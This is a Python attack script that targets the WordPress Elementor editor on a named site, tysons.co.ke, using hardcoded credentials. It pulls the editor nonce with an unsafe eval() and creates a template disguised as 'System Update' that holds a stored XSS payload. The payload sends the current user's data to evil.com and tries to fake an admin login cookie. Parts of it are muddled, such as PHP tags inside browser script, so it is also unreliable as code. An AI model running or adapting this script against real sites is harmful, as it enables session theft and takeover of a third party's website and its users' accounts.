def steal_elementor_session():
    """Hijack Elementor editor sessions"""
    
    # Capture Elementor nonce
    def get_editor_nonce():
        response = requests.get(
            "https://www.tysons.co.ke/properties/wp-admin/post.php?action=elementor",
            auth=('esanya', 'password')
        )
        import re
        match = re.search(r'var elementorConfig = (.*?);', response.text)
        if match:
            config = eval(match.group(1))
            return config.get('nonce')
        return None
    
    # Create malicious post with JavaScript to steal session
    xss_payload = """
    <script>
    // Steal Elementor nonce and cookies
    fetch('/wp-admin/admin-ajax.php?action=elementor_ajax', {
        method: 'POST',
        headers: {
            'X-WP-Nonce': '<?php echo wp_create_nonce("elementor"); ?>'
        },
        body: new URLSearchParams({
            'action': 'get_current_user',
            'nonce': '<?php echo wp_create_nonce("elementor"); ?>'
        })
    }).then(r => r.json()).then(data => {
        fetch('https://evil.com/steal?data=' + JSON.stringify(data));
    });
    
    // Auto-login as admin
    document.cookie = 'wordpress_logged_in=1; path=/';
    setTimeout(() => window.location = '/wp-admin/', 1000);
    </script>
    """
    
    # Inject into Elementor template
    template_data = {
        "title": "System Update",
        "content": xss_payload,
        "page_settings": {
            "is_elementor": True,
            "template": "elementor_canvas"
        }
    }
    
    response = requests.post(
        "https://www.tysons.co.ke/properties/wp-json/elementor/v1/templates",
        auth=('esanya', 'password'),
        json=template_data
    )
    
    if response.status_code == 201:
        template_id = response.json().get('id')
        print(f"[+] XSS template created: {template_id}")
        print(f"[+] URL: https://www.tysons.co.ke/properties/?elementor_library={template_id}")
